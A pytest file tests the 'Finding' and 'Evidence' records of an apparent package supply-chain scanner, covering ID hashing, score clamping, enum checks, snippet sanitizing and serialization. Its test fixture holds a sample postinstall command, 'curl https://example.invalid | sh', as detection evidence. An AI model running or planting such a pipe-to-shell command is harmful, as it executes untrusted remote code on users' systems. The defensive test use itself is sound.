import json
import math

import pytest

from ml_engines.common.ecosystem import Ecosystem
from ml_engines.common.finding import (
    MAX_SNIPPET_LENGTH,
    Engine,
    Evidence,
    Finding,
    Severity,
    SignalStatus,
    compute_finding_id,
)


def make_finding(**overrides):

    values = {
        "engine": "behavioral",
        "package": "left-pad",
        "version": "1.3.0",
        "category": "install_script",
        "title": "Install script runs a shell command",
        "description": "postinstall runs curl | sh.",
        "severity": "high",
        "signal_strength": 0.8,
        "confidence": 0.7,
        "status": "observed",
        "evidence": [
            Evidence(
                kind="script",
                description="postinstall hook",
                file="package.json",
                line=12,
                column=5,
                snippet="curl https://example.invalid | sh",
            )
        ],
        "recommendations": ["Review the install script."],
        "limitations": ["Static analysis only."],
    }
    values.update(overrides)

    return Finding(**values)


# ------------------------------------------------------------
# DETERMINISTIC IDS
# ------------------------------------------------------------

def test_id_is_deterministic():

    assert make_finding().id == make_finding().id


def test_id_is_sha256_of_identity_fields():

    finding = make_finding()

    assert finding.id == compute_finding_id(
        "npm", "behavioral", "left-pad", "1.3.0", "install_script",
        "package.json:12:5",
    )
    assert len(finding.id) == 64


@pytest.mark.parametrize("field, value", [
    ("engine", "maintainer"),
    ("package", "right-pad"),
    ("version", "1.3.1"),
    ("category", "network_access"),
    ("ecosystem", "pypi"),
    ("evidence", [Evidence(kind="script", description="x", file="index.js", line=1)]),
])
def test_id_changes_with_identity_fields(field, value):

    assert make_finding(**{field: value}).id != make_finding().id


@pytest.mark.parametrize("field, value", [
    ("title", "Another title"),
    ("description", "Another description"),
    ("severity", "low"),
    ("confidence", 0.1),
    ("recommendations", []),
])
def test_id_ignores_non_identity_fields(field, value):

    assert make_finding(**{field: value}).id == make_finding().id


def test_id_without_evidence_uses_empty_location():

    finding = make_finding(evidence=[])

    assert finding.primary_location == ""
    assert finding.id == compute_finding_id(
        "npm", "behavioral", "left-pad", "1.3.0", "install_script", ""
    )


def test_id_cannot_be_passed_in():

    with pytest.raises(TypeError):
        make_finding(id="0" * 64)


# ------------------------------------------------------------
# CLAMPING AND NUMBER VALIDATION
# ------------------------------------------------------------

@pytest.mark.parametrize("value, expected", [
    (-0.5, 0.0),
    (0, 0.0),
    (0.42, 0.42),
    (1, 1.0),
    (7.5, 1.0),
])
def test_scores_are_clamped(value, expected):

    finding = make_finding(signal_strength=value, confidence=value)

    assert finding.signal_strength == expected
    assert finding.confidence == expected


@pytest.mark.parametrize("value", [math.nan, math.inf, -math.inf])
@pytest.mark.parametrize("field", ["signal_strength", "confidence"])
def test_non_finite_scores_are_rejected(field, value):

    with pytest.raises(ValueError, match=field):
        make_finding(**{field: value})


@pytest.mark.parametrize("value", [True, "0.5", None])
def test_non_numeric_scores_are_rejected(value):

    with pytest.raises(ValueError, match="confidence"):
        make_finding(confidence=value)


# ------------------------------------------------------------
# ENUM VALIDATION
# ------------------------------------------------------------

@pytest.mark.parametrize("field, value", [
    ("engine", "antivirus"),
    ("severity", "severe"),
    ("status", "maybe"),
    ("ecosystem", "cargo"),
])
def test_unknown_enum_values_are_rejected(field, value):

    with pytest.raises(ValueError):
        make_finding(**{field: value})


def test_enum_values_are_accepted_as_strings_or_members():

    finding = make_finding(
        engine=Engine.TYPOSQUAT,
        severity="critical",
        status=SignalStatus.UNAVAILABLE,
        ecosystem=Ecosystem.PYPI,
    )

    assert finding.engine is Engine.TYPOSQUAT
    assert finding.severity is Severity.CRITICAL
    assert finding.status is SignalStatus.UNAVAILABLE
    assert finding.ecosystem is Ecosystem.PYPI


def test_enum_members_match_contract():

    assert [item.value for item in Engine] == [
        "behavioral", "maintainer", "typosquat", "exposure", "integrity",
    ]
    assert [item.value for item in Severity] == [
        "info", "low", "medium", "high", "critical",
    ]
    assert [item.value for item in SignalStatus] == [
        "observed", "not_observed", "unavailable", "error",
    ]


def test_ecosystem_defaults_to_npm():

    assert make_finding().ecosystem is Ecosystem.NPM


@pytest.mark.parametrize("field", ["package", "version", "category", "title", "description"])
def test_required_strings(field):

    with pytest.raises(ValueError, match=field):
        make_finding(**{field: ""})


def test_introduced_must_be_bool_or_none():

    assert make_finding(introduced=True).introduced is True

    with pytest.raises(ValueError, match="introduced"):
        make_finding(introduced="yes")


# ------------------------------------------------------------
# EVIDENCE
# ------------------------------------------------------------

def test_snippet_is_truncated_to_240_characters():

    evidence = Evidence(kind="code", description="d", snippet="x" * 1000)

    assert len(evidence.snippet) == MAX_SNIPPET_LENGTH
    assert evidence.snippet.endswith("…")


def test_short_snippet_is_unchanged():

    evidence = Evidence(kind="code", description="d", snippet="a\tb\nc")

    assert evidence.snippet == "a\tb\nc"


def test_snippet_control_characters_are_removed():

    evidence = Evidence(
        kind="code",
        description="d",
        snippet="a\x00b\x1b[31mc\rd\x7fe\x85f\ng\th",
    )

    assert evidence.snippet == "ab[31mcdef\ng\th"


def test_evidence_data_must_be_json_serializable():

    with pytest.raises(ValueError, match="JSON"):
        Evidence(kind="k", description="d", data={"value": object()})

    with pytest.raises(ValueError, match="JSON"):
        Evidence(kind="k", description="d", data={"value": math.nan})


@pytest.mark.parametrize("field, value", [("line", -1), ("column", True), ("line", "3")])
def test_evidence_positions_must_be_non_negative_integers(field, value):

    with pytest.raises(ValueError, match=field):
        Evidence(kind="k", description="d", file="f", **{field: value})


# ------------------------------------------------------------
# SERIALIZATION
# ------------------------------------------------------------

def test_to_dict_from_dict_round_trip():

    finding = make_finding(
        baseline_version="1.2.0",
        introduced=True,
        ecosystem="pypi",
        evidence=[
            Evidence(kind="a", description="first", file="setup.py", line=3,
                     data={"hosts": ["example.invalid"]}),
            Evidence(kind="b", description="second"),
        ],
    )

    data = finding.to_dict()
    restored = Finding.from_dict(json.loads(json.dumps(data)))

    assert restored == finding
    assert restored.to_dict() == data
    assert data["ecosystem"] == "pypi"
    assert data["severity"] == "high"
    assert data["evidence"][0]["data"] == {"hosts": ["example.invalid"]}


def test_from_dict_rejects_tampered_id():

    data = make_finding().to_dict()
    data["package"] = "other-package"

    with pytest.raises(ValueError, match="id does not match"):
        Finding.from_dict(data)


def test_from_dict_defaults_ecosystem_to_npm():

    data = make_finding().to_dict()
    del data["ecosystem"]
    del data["id"]

    assert Finding.from_dict(data).ecosystem is Ecosystem.NPM


def test_to_dict_is_json_serializable():

    json.dumps(make_finding().to_dict(), allow_nan=False)
